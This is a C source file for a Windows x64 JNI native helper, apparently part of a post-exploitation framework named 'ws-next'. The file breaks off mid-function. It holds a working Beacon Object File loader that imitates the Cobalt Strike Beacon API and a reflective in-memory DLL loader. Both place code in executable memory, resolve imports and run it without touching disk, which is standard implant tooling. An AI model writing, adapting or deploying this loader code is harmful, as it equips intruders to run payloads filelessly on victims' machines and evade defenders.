/*
 * ws-next self-developed native helper (Windows x64).
 *
 * JNI bridge for:
 *   - x64 COFF / Beacon Object File (BOF) loading + minimal Beacon API
 *   - in-memory PE64 (DLL) loading with DllMain + string_string_cdecl export call
 *
 * Built with MinGW-w64 gcc + JDK 8 jni.h:
 *   x86_64-w64-mingw32-gcc -shared -O2 -D_WIN32_WINNT=0x0601 \
 *     -I<jdk>/include -I<jdk>/include/win32 wsnext_native.c \
 *     -o wsnext_native_x64.dll -ladvapi32 -static-libgcc
 */
#include <jni.h>
#include <windows.h>
#include <tlhelp32.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdarg.h>

/* ------------------------------------------------------------------------- */
/* captured output                                                           */
/* ------------------------------------------------------------------------- */
#define OUT_MAX (8u * 1024u * 1024u)
static char *g_out = NULL;
static size_t g_out_len = 0;
static size_t g_out_cap = 0;
static CRITICAL_SECTION g_lock;
static LONG g_lock_init = 0;

static void lock_init(void) {
    if (InterlockedCompareExchange(&g_lock_init, 1, 0) == 0) {
        InitializeCriticalSection(&g_lock);
    }
    EnterCriticalSection(&g_lock);
}
static void lock_leave(void) { LeaveCriticalSection(&g_lock); }

static void out_reset(void) { g_out_len = 0; }
static void out_append(const void *p, size_t n) {
    if (!p || !n) return;
    if (g_out_len >= OUT_MAX) return;
    if (g_out_len + n > OUT_MAX) n = OUT_MAX - g_out_len;
    if (g_out_len + n > g_out_cap) {
        size_t cap = g_out_cap ? g_out_cap * 2 : 65536;
        while (cap < g_out_len + n) cap *= 2;
        if (cap > OUT_MAX) cap = OUT_MAX;
        char *q = (char *)realloc(g_out, cap);
        if (!q) return;
        g_out = q;
        g_out_cap = cap;
    }
    memcpy(g_out + g_out_len, p, n);
    g_out_len += n;
}

/* ------------------------------------------------------------------------- */
/* minimal Beacon API surface                                                */
/* ------------------------------------------------------------------------- */
typedef struct { char *original; char *buffer; int length; int size; } datap;
typedef struct { char *original; char *buffer; int length; int size; } formatp;

void BeaconDataParse(datap *parser, char *buffer, int size) {
    parser->original = buffer;
    parser->buffer = buffer;
    parser->length = 0;
    parser->size = size;
}
int BeaconDataInt(datap *parser) {
    int v = 0;
    if (parser->length + 4 <= parser->size) {
        memcpy(&v, parser->buffer + parser->length, 4);
        parser->length += 4;
    }
    return v;
}
short BeaconDataShort(datap *parser) {
    short v = 0;
    if (parser->length + 2 <= parser->size) {
        memcpy(&v, parser->buffer + parser->length, 2);
        parser->length += 2;
    }
    return v;
}
int BeaconDataLength(datap *parser) { return parser->length; }
char *BeaconDataExtract(datap *parser, int *size) {
    int len = 0;
    if (parser->length + 4 > parser->size) return NULL;
    memcpy(&len, parser->buffer + parser->length, 4);
    parser->length += 4;
    if (len < 0 || parser->length + len > parser->size) return NULL;
    char *out = parser->buffer + parser->length;
    parser->length += len;
    if (size) *size = len;
    return out;
}
char *BeaconDataPtr(datap *parser, int size) {
    if (size < 0 || parser->length + size > parser->size) return NULL;
    char *out = parser->buffer + parser->length;
    parser->length += size;
    return out;
}
void BeaconOutput(int type, char *data, int len) {
    (void)type;
    if (data && len > 0) out_append(data, (size_t)len);
}
void BeaconPrintf(int type, char *fmt, ...) {
    char buf[8192];
    va_list ap;
    int n;
    if (!fmt) return;
    va_start(ap, fmt);
    n = vsnprintf(buf, sizeof(buf), fmt, ap);
    va_end(ap);
    if (n > 0) out_append(buf, (size_t)(n < (int)sizeof(buf) ? n : (int)sizeof(buf) - 1));
    (void)type;
}
int BeaconIsAdmin(void) {
    HANDLE tok = NULL;
    TOKEN_ELEVATION elev;
    DWORD sz = sizeof(elev);
    int admin = 0;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &tok)) return 0;
    if (GetTokenInformation(tok, TokenElevation, &elev, sizeof(elev), &sz)) {
        admin = elev.TokenIsElevated ? 1 : 0;
    }
    CloseHandle(tok);
    return admin;
}
void BeaconFormatAlloc(formatp *format, int maxsz) {
    if (maxsz < 16) maxsz = 16;
    format->original = (char *)calloc(1, (size_t)maxsz);
    format->buffer = format->original;
    format->length = 0;
    format->size = format->original ? maxsz : 0;
}
void BeaconFormatReset(formatp *format) { format->length = 0; }
void BeaconFormatAppend(formatp *format, char *text, int len) {
    if (!format->buffer || !text || len <= 0) return;
    int avail = format->size - format->length - 1;
    if (avail <= 0) return;
    if (len > avail) len = avail;
    memcpy(format->buffer + format->length, text, (size_t)len);
    format->length += len;
    format->buffer[format->length] = 0;
}
void BeaconFormatPrintf(formatp *format, char *fmt, ...) {
    char buf[4096];
    va_list ap;
    int n;
    if (!format->buffer || !fmt) return;
    va_start(ap, fmt);
    n = vsnprintf(buf, sizeof(buf), fmt, ap);
    va_end(ap);
    if (n > 0) BeaconFormatAppend(format, buf, n < (int)sizeof(buf) ? n : (int)sizeof(buf) - 1);
}
char *BeaconFormatToString(formatp *format, int *size) {
    if (size) *size = format->length;
    return format->buffer;
}
char *BeaconFormatToBuffer(formatp *format, int *size) { return BeaconFormatToString(format, size); }
void BeaconFormatFree(formatp *format) {
    if (format->original) free(format->original);
    format->original = format->buffer = NULL;
    format->length = format->size = 0;
}

typedef struct { const char *name; void *fn; } api_entry;
static const api_entry kBeaconApis[] = {
    {"BeaconDataParse", (void *)BeaconDataParse},
    {"BeaconDataInt", (void *)BeaconDataInt},
    {"BeaconDataShort", (void *)BeaconDataShort},
    {"BeaconDataLength", (void *)BeaconDataLength},
    {"BeaconDataExtract", (void *)BeaconDataExtract},
    {"BeaconDataPtr", (void *)BeaconDataPtr},
    {"BeaconOutput", (void *)BeaconOutput},
    {"BeaconPrintf", (void *)BeaconPrintf},
    {"BeaconIsAdmin", (void *)BeaconIsAdmin},
    {"BeaconFormatAlloc", (void *)BeaconFormatAlloc},
    {"BeaconFormatReset", (void *)BeaconFormatReset},
    {"BeaconFormatAppend", (void *)BeaconFormatAppend},
    {"BeaconFormatPrintf", (void *)BeaconFormatPrintf},
    {"BeaconFormatToString", (void *)BeaconFormatToString},
    {"BeaconFormatToBuffer", (void *)BeaconFormatToBuffer},
    {"BeaconFormatFree", (void *)BeaconFormatFree},
    {NULL, NULL},
};

static void *find_beacon_api(const char *name) {
    int i;
    for (i = 0; kBeaconApis[i].name; i++) {
        if (strcmp(kBeaconApis[i].name, name) == 0) return kBeaconApis[i].fn;
    }
    return NULL;
}

/* ------------------------------------------------------------------------- */
/* system symbol resolution                                                  */
/* ------------------------------------------------------------------------- */
static const char *kDlls[] = {
    "kernel32.dll", "ntdll.dll", "advapi32.dll", "user32.dll", "ws2_32.dll",
    "shell32.dll", "ole32.dll", "oleaut32.dll", "msvcrt.dll", "ucrtbase.dll",
    "psapi.dll", "iphlpapi.dll", "wtsapi32.dll", "netapi32.dll", "crypt32.dll",
    NULL,
};
static HMODULE g_dlls[16];

static void *resolve_system_symbol(const char *name) {
    int i;
    FARPROC p;
    const char *dollar = strchr(name, '$');
    if (dollar) {
        char dll[128];
        size_t n = (size_t)(dollar - name);
        HMODULE m;
        if (n > 0 && n + 5 < sizeof(dll)) {
            memcpy(dll, name, n);
            dll[n] = 0;
            m = GetModuleHandleA(dll);
            if (!m) {
                char dll2[132];
                strcpy(dll2, dll);
                if (!strchr(dll2, '.')) strcat(dll2, ".dll");
                m = LoadLibraryA(dll2);
            }
            if (m) {
                p = GetProcAddress(m, dollar + 1);
                if (p) return (void *)p;
            }
        }
    }
    p = GetProcAddress(GetModuleHandleA("kernel32.dll"), name);
    if (p) return (void *)p;
    for (i = 0; kDlls[i]; i++) {
        if (!g_dlls[i]) g_dlls[i] = LoadLibraryA(kDlls[i]);
        if (!g_dlls[i]) continue;
        p = GetProcAddress(g_dlls[i], name);
        if (p) return (void *)p;
    }
    return NULL;
}

/* ------------------------------------------------------------------------- */
/* COFF (x64) loader                                                         */
/* ------------------------------------------------------------------------- */
#pragma pack(push, 1)
typedef struct {
    uint16_t machine;
    uint16_t nsec;
    uint32_t timestamp;
    uint32_t symptr;
    uint32_t nsym;
    uint16_t optsz;
    uint16_t chars;
} coff_file_hdr;
typedef struct {
    char name[8];
    uint32_t vsize;
    uint32_t vaddr;
    uint32_t rawsize;
    uint32_t rawptr;
    uint32_t relocptr;
    uint32_t lineptr;
    uint16_t nreloc;
    uint16_t nline;
    uint32_t chars;
} coff_sec_hdr;
typedef struct {
    uint32_t vaddr;
    uint32_t symidx;
    uint16_t type;
} coff_reloc;
typedef struct {
    char name[8];
    uint32_t value;
    int16_t secnum;
    uint16_t type;
    uint8_t sclass;
    uint8_t naux;
} coff_sym;
#pragma pack(pop)

static int read_u32(const unsigned char *p) {
    uint32_t v;
    memcpy(&v, p, 4);
    return (int)v;
}
static int read_u16(const unsigned char *p) {
    uint16_t v;
    memcpy(&v, p, 2);
    return (int)v;
}

static char *coff_symbol_name(const unsigned char *base, size_t len, uint32_t symptr, uint32_t nsym,
                              const coff_sym *sym, char *buf, size_t bufsz) {
    if (sym->name[0] == 0 && sym->name[1] == 0 && sym->name[2] == 0 && sym->name[3] == 0) {
        uint32_t off = (uint32_t)read_u32((const unsigned char *)sym->name + 4);
        size_t strtab = (size_t)symptr + (size_t)nsym * 18;
        size_t pos = strtab + off;
        size_t n = 0;
        if (pos < len) {
            while (pos + n < len && n + 1 < bufsz && base[pos + n] != 0) {
                buf[n] = (char)base[pos + n];
                n++;
            }
        }
        buf[n] = 0;
        return buf;
    } else {
        size_t n = 0;
        while (n < 8 && n + 1 < bufsz && sym->name[n] != 0) {
            buf[n] = sym->name[n];
            n++;
        }
        buf[n] = 0;
        return buf;
    }
}

/* Result buffers for Java bridge. */
typedef struct {
    int ok;
    char err[512];
    char *out;
    size_t out_len;
    char *inspect;
} native_result;

static void set_err(char *err, size_t cap, const char *msg) {
    if (!err || cap == 0) return;
    strncpy(err, msg, cap - 1);
    err[cap - 1] = 0;
}

static void coff_inspect(const unsigned char *buf, size_t len, char *out, size_t cap, int *is_x64,
                         int *ok) {
    const coff_file_hdr *h;
    int i;
    size_t pos;
    *ok = 0;
    *is_x64 = 0;
    if (len < sizeof(coff_file_hdr)) {
        set_err(out, cap, "file too small for COFF header");
        return;
    }
    h = (const coff_file_hdr *)buf;
    *is_x64 = (h->machine == 0x8664);
    if (h->machine != 0x8664 && h->machine != 0x014c) {
        snprintf(out, cap, "unsupported COFF machine 0x%04x", h->machine);
        return;
    }
    if (h->nsec == 0 || h->nsec > 96) {
        snprintf(out, cap, "invalid COFF section count %u", h->nsec);
        return;
    }
    if ((size_t)h->symptr + (size_t)h->nsym * 18 > len) {
        set_err(out, cap, "COFF symbol table out of range");
        return;
    }
    snprintf(out, cap, "machine=%s sections=%u symbols=%u exports=", h->machine == 0x8664 ? "x64" : "x86",
             (unsigned)h->nsec, (unsigned)h->nsym);
    pos = strlen(out);
    for (i = 0; i < (int)h->nsym && pos + 64 < cap; i++) {
        const coff_sym *sym = (const coff_sym *)(buf + h->symptr + (size_t)i * 18);
        char name[256];
        if (sym->secnum > 0 && sym->sclass == 2) { /* external defined */
            coff_symbol_name(buf, len, h->symptr, h->nsym, sym, name, sizeof(name));
            if (name[0]) {
                int n = snprintf(out + pos, cap - pos, "%s%s", pos ? (out[pos - 1] == '=' ? "" : ",") : "", name);
                if (n > 0) pos += (size_t)n;
            }
        }
        i += sym->naux;
    }
    *ok = 1;
}

static void coff_run(const unsigned char *buf, size_t len, const char *entry, const unsigned char *args,
                     int args_len, native_result *res) {
    const coff_file_hdr *h;
    const coff_sec_hdr *secs;
    size_t i;
    uint32_t sec_base_off[96];
    uint64_t sec_va[96];
    uint64_t block = 0;
    size_t block_size = 0;
    char **undef_names = NULL;
    uint64_t *undef_targets = NULL;
    uint64_t *sym_addrs = NULL;
    int n_undef = 0, undef_cap = 0;
    size_t thunk_off;
    uint64_t entry_va = 0;

    res->ok = 0;
    res->err[0] = 0;
    res->out = NULL;
    res->out_len = 0;
    if (len < sizeof(coff_file_hdr)) {
        set_err(res->err, sizeof(res->err), "COFF too small");
        return;
    }
    h = (const coff_file_hdr *)buf;
    if (h->machine != 0x8664) {
        char m[128];
        snprintf(m, sizeof(m), "unsupported COFF machine 0x%04x (need x64)", h->machine);
        set_err(res->err, sizeof(res->err), m);
        return;
    }
    if (h->nsec == 0 || h->nsec > 96) {
        set_err(res->err, sizeof(res->err), "invalid section count");
        return;
    }
    secs = (const coff_sec_hdr *)(buf + sizeof(coff_file_hdr) + h->optsz);
    if ((const unsigned char *)(secs + h->nsec) > buf + len) {
        set_err(res->err, sizeof(res->err), "section headers out of range");
        return;
    }
    if ((size_t)h->symptr + (size_t)h->nsym * 18 > len) {
        set_err(res->err, sizeof(res->err), "symbol table out of range");
        return;
    }

    /* Lay out sections in one contiguous executable block. */
    block_size = 0;
    for (i = 0; i < h->nsec; i++) {
        size_t sz = secs[i].rawsize;
        if (sz > 0 && (size_t)secs[i].rawptr + sz > len) {
            set_err(res->err, sizeof(res->err), "section raw data out of range");
            return;
        }
        sec_base_off[i] = (uint32_t)((block_size + 15) & ~(size_t)15);
        block_size = sec_base_off[i] + (sz ? sz : 16);
        block_size = (block_size + 15) & ~(size_t)15;
    }

    sym_addrs = (uint64_t *)calloc((size_t)h->nsym + 1, sizeof(uint64_t));
    if (!sym_addrs) {
        set_err(res->err, sizeof(res->err), "out of memory");
        return;
    }

    /* Collect undefined external symbols. */
    for (i = 0; i < h->nsym; i++) {
        const coff_sym *sym = (const coff_sym *)(buf + h->symptr + i * 18);
        char nm[256];
        if (sym->secnum == 0 && sym->sclass == 2) {
            coff_symbol_name(buf, len, h->symptr, h->nsym, sym, nm, sizeof(nm));
            if (nm[0] == 0) {
                i += sym->naux;
                continue;
            }
            if (n_undef == undef_cap) {
                undef_cap = undef_cap ? undef_cap * 2 : 64;
                undef_names = (char **)realloc(undef_names, (size_t)undef_cap * sizeof(char *));
            }
            undef_names[n_undef] = (char *)malloc(strlen(nm) + 1);
            strcpy(undef_names[n_undef], nm);
            n_undef++;
        }
        i += sym->naux;
    }
    undef_targets = (uint64_t *)calloc((size_t)(n_undef > 0 ? n_undef : 1), sizeof(uint64_t));
    if (!undef_targets) {
        set_err(res->err, sizeof(res->err), "out of memory");
        goto cleanup;
    }

    thunk_off = (block_size + 15) & ~(size_t)15;
    block_size = thunk_off + (size_t)(n_undef > 0 ? n_undef : 1) * 32 + 64;
    block = (uint64_t)(uintptr_t)VirtualAlloc(NULL, block_size, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!block) {
        char m[128];
        snprintf(m, sizeof(m), "VirtualAlloc failed: %lu", (unsigned long)GetLastError());
        set_err(res->err, sizeof(res->err), m);
        goto cleanup;
    }
    for (i = 0; i < h->nsec; i++) sec_va[i] = block + sec_base_off[i];
    for (i = 0; i < h->nsec; i++) {
        if (secs[i].rawsize > 0 && secs[i].rawptr > 0) {
            memcpy((void *)(uintptr_t)sec_va[i], buf + secs[i].rawptr, secs[i].rawsize);
        }
    }

    /* Resolve undefined symbols into pointer cells / trampolines in the thunk area. */
    {
        size_t thunk_cursor = thunk_off;
        int u;
        for (u = 0; u < n_undef; u++) {
            const char *nm = undef_names[u];
            int is_imp = (strncmp(nm, "__imp_", 6) == 0);
            const char *plain = is_imp ? nm + 6 : nm;
            void *fn = find_beacon_api(plain);
            if (!fn) fn = resolve_system_symbol(plain);
            if (!fn) {
                char m[512];
                snprintf(m, sizeof(m), "unresolved BOF symbol: %s", nm);
                set_err(res->err, sizeof(res->err), m);
                goto cleanup;
            }
            if (is_imp) {
                uint64_t cell = block + thunk_cursor;
                memcpy((void *)(uintptr_t)cell, &fn, sizeof(fn));
                thunk_cursor += 8;
                undef_targets[u] = cell;
            } else {
                unsigned char *t = (unsigned char *)(uintptr_t)(block + thunk_cursor);
                t[0] = 0x48; /* mov rax, imm64 */
                t[1] = 0xB8;
                memcpy(t + 2, &fn, 8);
                t[10] = 0xFF; /* jmp rax */
                t[11] = 0xE0;
                undef_targets[u] = block + thunk_cursor;
                thunk_cursor += 16;
            }
        }
    }

    /* Build per-symbol-index addresses. */
    for (i = 0; i < h->nsym; i++) {
        const coff_sym *sym = (const coff_sym *)(buf + h->symptr + i * 18);
        uint64_t va = 0;
        if (sym->secnum > 0 && sym->secnum <= (int16_t)h->nsec) {
            va = sec_va[sym->secnum - 1] + sym->value;
        } else if (sym->secnum == -1) {
            va = sym->value;
        } else if (sym->secnum == 0 && sym->sclass == 2) {
            char nm[256];
            int u;
            coff_symbol_name(buf, len, h->symptr, h->nsym, sym, nm, sizeof(nm));
            for (u = 0; u < n_undef; u++) {
                if (strcmp(undef_names[u], nm) == 0) {
                    va = undef_targets[u];
                    break;
                }
            }
        }
        sym_addrs[i] = va;
        i += sym->naux;
    }

    /* Find entry symbol (default "go"). */
    for (i = 0; i < h->nsym; i++) {
        const coff_sym *sym = (const coff_sym *)(buf + h->symptr + i * 18);
        char nm[256];
        if (sym->secnum > 0 && sym->sclass == 2) {
            coff_symbol_name(buf, len, h->symptr, h->nsym, sym, nm, sizeof(nm));
            if ((entry && entry[0] && strcmp(nm, entry) == 0) ||
                ((!entry || !entry[0]) && strcmp(nm, "go") == 0)) {
                entry_va = sym_addrs[i];
                break;
            }
        }
        i += sym->naux;
    }
    if (!entry_va) {
        char m[256];
        snprintf(m, sizeof(m), "entry symbol not found: %s", (entry && entry[0]) ? entry : "go");
        set_err(res->err, sizeof(res->err), m);
        goto cleanup;
    }

    /* Apply relocations. */
    for (i = 0; i < h->nsec; i++) {
        size_t r;
        const coff_reloc *rels;
        if (secs[i].nreloc == 0 || secs[i].relocptr == 0) continue;
        if ((size_t)secs[i].relocptr + (size_t)secs[i].nreloc * sizeof(coff_reloc) > len) {
            set_err(res->err, sizeof(res->err), "relocation table out of range");
            goto cleanup;
        }
        rels = (const coff_reloc *)(buf + secs[i].relocptr);
        for (r = 0; r < secs[i].nreloc; r++) {
            uint64_t target = sec_va[i] + rels[r].vaddr;
            uint64_t sym = rels[r].symidx < h->nsym ? sym_addrs[rels[r].symidx] : 0;
            uint16_t type = rels[r].type;
            switch (type) {
            case 0:
                break;
            case 1: { /* ADDR64 */
                uint64_t *p64 = (uint64_t *)(uintptr_t)target;
                *p64 += sym;
                break;
            }
            case 2: { /* ADDR32 */
                uint32_t *p32 = (uint32_t *)(uintptr_t)target;
                *p32 += (uint32_t)sym;
                break;
            }
            case 3: { /* ADDR32NB */
                uint32_t *p32 = (uint32_t *)(uintptr_t)target;
                *p32 += (uint32_t)(sym - block);
                break;
            }
            case 4:
            case 5:
            case 6:
            case 7:
            case 8:
            case 9: { /* REL32 / REL32_1..5 */
                int extra = (type == 4) ? 0 : (type - 4);
                int32_t *p32 = (int32_t *)(uintptr_t)target;
                *p32 += (int32_t)((int64_t)sym - (int64_t)(target + 4 + extra));
                break;
            }
            default:
                break;
            }
        }
    }

    /* Invoke BOF entry: void go(char* args, int len). */
    out_reset();
    {
        typedef void (*bof_fn)(char *, int);
        bof_fn fn = (bof_fn)(uintptr_t)entry_va;
        char *a = (char *)calloc(1, (size_t)(args_len > 0 ? args_len : 1));
        if (!a) {
            set_err(res->err, sizeof(res->err), "out of memory");
            goto cleanup;
        }
        if (args_len > 0 && args) memcpy(a, args, (size_t)args_len);
        fn(a, args_len);
        free(a);
    }
    res->ok = 1;
    if (g_out_len > 0) {
        res->out = (char *)malloc(g_out_len);
        if (res->out) {
            memcpy(res->out, g_out, g_out_len);
            res->out_len = g_out_len;
        }
    }

cleanup:
    if (undef_names) {
        int u;
        for (u = 0; u < n_undef; u++) free(undef_names[u]);
        free(undef_names);
    }
    free(undef_targets);
    free(sym_addrs);
    if (block) VirtualFree((void *)(uintptr_t)block, 0, MEM_RELEASE);
}

/* ------------------------------------------------------------------------- */
/* PE64 in-memory loader (reflective DLL)                                    */
/* ------------------------------------------------------------------------- */
static int rva_to_off(const unsigned char *buf, size_t len, DWORD rva, size_t *off) {
    const IMAGE_DOS_HEADER *dos = (const IMAGE_DOS_HEADER *)buf;
    const IMAGE_NT_HEADERS64 *nt;
    const IMAGE_SECTION_HEADER *sec;
    int i;
    if (len < sizeof(*dos) || dos->e_magic != IMAGE_DOS_SIGNATURE) return 0;
    if ((size_t)dos->e_lfanew + sizeof(IMAGE_NT_HEADERS64) > len) return 0;
    nt = (const IMAGE_NT_HEADERS64 *)(buf + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) return 0;
    sec = IMAGE_FIRST_SECTION(nt);
    for (i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        DWORD vsz = sec[i].Misc.VirtualSize ? sec[i].Misc.VirtualSize : sec[i].SizeOfRawData;
        if (rva >= sec[i].VirtualAddress && rva < sec[i].VirtualAddress + vsz) {
            *off = (size_t)(rva - sec[i].VirtualAddress) + sec[i].PointerToRawData;
            if (*off >= len) return 0;
            return 1;
        }
    }
    if (rva < nt->OptionalHeader.SizeOfHeaders && rva < len) {
        *off = rva;
        return 1;
    }
    return 0;
}

static int load_pe64(const unsigned char *buf, size_t len, uint64_t *out_base, char *err, size_t errcap,
                     const char **out_export_hint) {
    const IMAGE_DOS_HEADER *dos = (const IMAGE_DOS_HEADER *)buf;
    const IMAGE_NT_HEADERS64 *nt;
    const IMAGE_SECTION_HEADER *sec;
    const IMAGE_DATA_DIRECTORY *dirs;
    uint64_t base = 0;
    uintptr_t delta;
    int i;
    (void)out_export_hint;
    *out_base = 0;
    if (len < sizeof(*dos) || dos->e_magic != IMAGE_DOS_SIGNATURE) {
        set_err(err, errcap, "not a PE file (bad MZ)");
        return 0;
    }
    if ((size_t)dos->e_lfanew + sizeof(IMAGE_NT_HEADERS64) > len) {
        set_err(err, errcap, "PE header out of range");
        return 0;
    }
    nt = (const IMAGE_NT_HEADERS64 *)(buf + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) {
        set_err(err, errcap, "bad PE signature");
        return 0;
    }
    if (nt->FileHeader.Machine != IMAGE_FILE_MACHINE_AMD64 ||
        nt->OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC) {
        set_err(err, errcap, "reflective DLL loader requires x64 PE32+");
        return 0;
    }
    {
        SIZE_T img_size = nt->OptionalHeader.SizeOfImage;
        if (img_size == 0 || img_size > 256u * 1024u * 1024u) {
            set_err(err, errcap, "invalid SizeOfImage");
            return 0;
        }
        base = (uint64_t)(uintptr_t)VirtualAlloc(NULL, img_size, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
        if (!base) {
            char m[128];
            snprintf(m, sizeof(m), "VirtualAlloc failed: %lu", (unsigned long)GetLastError());
            set_err(err, errcap, m);
            return 0;
        }
        memset((void *)(uintptr_t)base, 0, img_size);
        memcpy((void *)(uintptr_t)base, buf,
               nt->OptionalHeader.SizeOfHeaders < len ? nt->OptionalHeader.SizeOfHeaders : len);
        sec = IMAGE_FIRST_SECTION(nt);
        for (i = 0; i < nt->FileHeader.NumberOfSections; i++) {
            DWORD sz = sec[i].SizeOfRawData;
            if (sec[i].PointerToRawData + sz > len) {
                set_err(err, errcap, "section raw data out of range");
                return 0;
            }
            if (sz > 0) {
                memcpy((void *)(uintptr_t)(base + sec[i].VirtualAddress), buf + sec[i].PointerToRawData, sz);
            }
        }
    }
    delta = (uintptr_t)(base - nt->OptionalHeader.ImageBase);
    dirs = nt->OptionalHeader.DataDirectory;
    /* base relocations */
    if (delta != 0 && dirs[IMAGE_DIRECTORY_ENTRY_BASERELOC].VirtualAddress &&
        dirs[IMAGE_DIRECTORY_ENTRY_BASERELOC].Size) {
        size_t off;
        if (!rva_to_off(buf, len, dirs[IMAGE_DIRECTORY_ENTRY_BASERELOC].VirtualAddress, &off)) {
            set_err(err, errcap, "reloc directory out of range");
            return 0;
        }
        {
            size_t end = off + dirs[IMAGE_DIRECTORY_ENTRY_BASERELOC].Size;
            while (off + sizeof(IMAGE_BASE_RELOCATION) <= end && off < len) {
                const IMAGE_BASE_RELOCATION *blk = (const IMAGE_BASE_RELOCATION *)(buf + off);
                size_t n = (blk->SizeOfBlock >= sizeof(*blk)) ? (blk->SizeOfBlock - sizeof(*blk)) / 2 : 0;
                const WORD *entries = (const WORD *)(buf + off + sizeof(*blk));
                size_t k;
                if (blk->SizeOfBlock == 0) break;
                for (k = 0; k < n; k++) {
                    WORD type = entries[k] >> 12;
                    DWORD rva = blk->VirtualAddress + (entries[k] & 0xfff);
                    unsigned char *p = (unsigned char *)(uintptr_t)(base + rva);
                    if (type == IMAGE_REL_BASED_DIR64) {
                        *(uint64_t *)p += (uint64_t)delta;
                    } else if (type == IMAGE_REL_BASED_HIGHLOW) {
                        *(uint32_t *)p += (uint32_t)delta;
                    }
                }
                off += blk->SizeOfBlock;
            }
        }
    }
    /* imports */
    if (dirs[IMAGE_DIRECTORY_ENTRY_IMPORT].VirtualAddress && dirs[IMAGE_DIRECTORY_ENTRY_IMPORT].Size) {
        size_t off;
        if (!rva_to_off(buf, len, dirs[IMAGE_DIRECTORY_ENTRY_IMPORT].VirtualAddress, &off)) {
            set_err(err, errcap, "import directory out of range");
            return 0;
        }
        {
            const IMAGE_IMPORT_DESCRIPTOR *desc = (const IMAGE_IMPORT_DESCRIPTOR *)(buf + off);
            while (off + sizeof(*desc) <= len && desc->Name) {
                size_t noff;
                char dllname[260];
                HMODULE mod;
                size_t ioff;
                if (!rva_to_off(buf, len, desc->Name, &noff)) {
                    set_err(err, errcap, "import dll name out of range");
                    return 0;
                }
                strncpy(dllname, (const char *)(buf + noff), sizeof(dllname) - 1);
                dllname[sizeof(dllname) - 1] = 0;
                mod = LoadLibraryA(dllname);
                if (!mod) {
                    char m[320];
                    snprintf(m, sizeof(m), "import dll load failed: %s", dllname);
                    set_err(err, errcap, m);
                    return 0;
                }
                if (!rva_to_off(buf, len,
                                desc->OriginalFirstThunk ? desc->OriginalFirstThunk : desc->FirstThunk,
                                &ioff)) {
                    set_err(err, errcap, "import thunk out of range");
                    return 0;
                }
                {
                    const IMAGE_THUNK_DATA64 *ths = (const IMAGE_THUNK_DATA64 *)(buf + ioff);
                    size_t k = 0;
                    while (ths[k].u1.AddressOfData) {
                        uint64_t slot = base + desc->FirstThunk + k * 8;
                        uint64_t func = 0;
                        if (ths[k].u1.Ordinal & IMAGE_ORDINAL_FLAG64) {
                            func = (uint64_t)(uintptr_t)GetProcAddress(mod, (LPCSTR)(uintptr_t)(ths[k].u1.Ordinal & 0xffff));
                        } else {
                            size_t hoff;
                            if (rva_to_off(buf, len, (DWORD)ths[k].u1.AddressOfData, &hoff)) {
                                const char *fname = (const char *)(buf + hoff + 2);
                                func = (uint64_t)(uintptr_t)GetProcAddress(mod, fname);
                            }
                        }
                        if (!func) {
                            char m[320];
                            snprintf(m, sizeof(m), "unresolved import in %s (index %u)", dllname, (unsigned)k);
                            set_err(err, errcap, m);
                            return 0;
                        }
                        *(uint64_t *)(uintptr_t)slot = func;
                        k++;
                    }
                }
                off += sizeof(*desc);
                desc++;
            }
        }
    }
    *out_base = base;
    return 1;
}

static void *pe64_find_export(uint64_t base, const char *name) {
    const IMAGE_DOS_HEADER *dos = (const IMAGE_DOS_HEADER *)(uintptr_t)base;
    const IMAGE_NT_HEADERS64 *nt = (const IMAGE_NT_HEADERS64 *)(uintptr_t)(base + dos->e_lfanew);
    const IMAGE_DATA_DIRECTORY *ed = &nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    const IMAGE_EXPORT_DIRECTORY *exp;
    const DWORD *names;
    const WORD *ords;
    const DWORD *funcs;
    DWORD i;
    if (!ed->VirtualAddress || !ed->Size) return NULL;
    exp = (const IMAGE_EXPORT_DIRECTORY *)(uintptr_t)(base + ed->VirtualAddress);
    names = (const DWORD *)(uintptr_t)(base + exp->AddressOfNames);
    ords = (const WORD *)(uintptr_t)(base + exp->AddressOfNameOrdinals);
    funcs = (const DWORD *)(uintptr_t)(base + exp->AddressOfFunctions);
    for (i = 0; i < exp->NumberOfNames; i++) {
        const char *n = (const char *)(uintptr_t)(base + names[i]);
        if (strcmp(n, name) == 0) {
            return (void *)(uintptr_t)(base + funcs[ords[i]]);
        }
    }
    return NULL;
}

/* ------------------------------------------------------------------------- */
/* JNI helpers                                                               */
/* ------------------------------------------------------------------------- */
static jobjectArray make_result_array(JNIEnv *env, int ok, const void *out, size_t out_len, const char *err) {
    jclass obj_cls = (*env)->FindClass(env, "java/lang/Object");
    jclass bool_cls = (*env)->FindClass(env, "java/lang/Boolean");
    jobjectArray arr;
    jobject jbool;
    jmethodID bool_ctor;
    jbyteArray jbytes = NULL;

    arr = (*env)->NewObjectArray(env, 3, obj_cls, NULL);
    bool_ctor = (*env)->GetMethodID(env, bool_cls, "<init>", "(Z)V");
    jbool = (*env)->NewObject(env, bool_cls, bool_ctor, ok ? JNI_TRUE : JNI_FALSE);
    (*env)->SetObjectArrayElement(env, arr, 0, jbool);
    if (out && out_len > 0) {
        jbytes = (*env)->NewByteArray(env, (jsize)out_len);
        (*env)->SetByteArrayRegion(env, jbytes, 0, (jsize)out_len, (const jbyte *)out);
        (*env)->SetObjectArrayElement(env, arr, 1, jbytes);
    }
    if (err && err[0]) {
        jstring jerr = (*env)->NewStringUTF(env, err);
        (*env)->SetObjectArrayElement(env, arr, 2, jerr);
    }
    return arr;
}

/* ------------------------------------------------------------------------- */
/* JNI entry points: BofModule                                               */
/* ------------------------------------------------------------------------- */
JNIEXPORT jobjectArray JNICALL Java_zq7kx_modules_BofModule_getProcessArchNative(JNIEnv *env, jclass cls) {
    SYSTEM_INFO si;
    char buf[64];
    (void)cls;
    GetNativeSystemInfo(&si);
    if (si.wProcessorArchitecture == PROCESSOR_ARCHITECTURE_AMD64) {
        strcpy(buf, "x64");
